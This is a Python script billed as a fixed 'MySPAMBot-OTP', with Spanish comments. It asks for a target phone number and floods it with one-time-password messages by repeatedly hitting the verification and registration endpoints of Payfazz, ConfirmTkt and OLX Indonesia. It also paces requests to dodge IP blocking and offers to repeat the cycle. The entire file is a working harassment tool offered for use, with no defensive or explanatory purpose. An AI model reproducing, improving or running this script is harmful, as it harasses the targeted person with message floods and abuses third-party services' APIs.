import sys
import subprocess
import time
import random
import os
import json

# Instalación automática de dependencias si faltan
try:
    import requests
    from bs4 import BeautifulSoup as bs
except ImportError:
    subprocess.check_call([sys.executable, "-m", "pip", "install", 'requests', 'bs4'])
    import requests
    from bs4 import BeautifulSoup as bs

# Colores
hijau   =   "\033[1;92m"
putih   =   "\033[1;97m"
kuning  =   "\033[1;93m"
merah   =   "\033[1;91m"
biru    =   "\033[1;96m"

def autoketik(s):
    for c in s + "\n":
        sys.stdout.write(c)
        sys.stdout.flush()
        time.sleep(0.03)

def jam(nomor):
    # El bot intentará usar estos servicios. Si uno falla, pasará al siguiente.
    print(f"\n{hijau}[!] Iniciando ráfagas de mensajes...{putih}")
    
    # Reducimos el número para procesar (puedes cambiar el rango)
    for i in range(1, 21): 
        print(f"{putih}[{i}] Intentando enviar OTP...")
        
        # --- SERVIDOR 1: PAYFAZZ ---
        try:
            requests.post(
                "https://api.payfazz.com/v2/phoneVerifications",
                data={"phone": nomor},
                headers={"User-Agent": "Mozilla/5.0"},
                timeout=5
            )
        except:
            pass # Si falla, no hace nada y sigue

        # --- SERVIDOR 2: CONFIRMTKT ---
        try:
            requests.get(
                f"https://securedapi.confirmtkt.com/api/platform/register?mobileNumber={nomor}",
                timeout=5
            )
        except:
            pass

        # --- SERVIDOR 3: OLX (Ejemplo de bypass) ---
        try:
            requests.post(
                "https://www.olx.co.id/api/auth/authenticate",
                json={"username": nomor, "type": "phone"},
                timeout=5
            )
        except:
            pass

        time.sleep(0.5) # Evita que te bloqueen la IP rápido

def start(nomor, x):
    os.system("clear")
    if x == 0:
        autoketik(f"{merah}SpamBot para {putih}{nomor} {hijau}está LISTO.{putih}")
    jam(nomor)
    
    print(f"\n{kuning}Ciclo finalizado.{putih}")
    repetir = input("¿Repetir proceso? (s/n): ")
    if repetir.lower() == 's':
        start(nomor, 1)

def main():
    os.system("clear")
    print(f"{hijau}=== MySPAMBot-OTP Arreglado ==={putih}")
    print(f"{kuning}Nota: Algunos servidores antiguos pueden no responder.{putih}")
    
    target = input(f"\n{putih}Número de objetivo: ")
    if target:
        start(target, 0)

if __name__ == "__main__":
    main()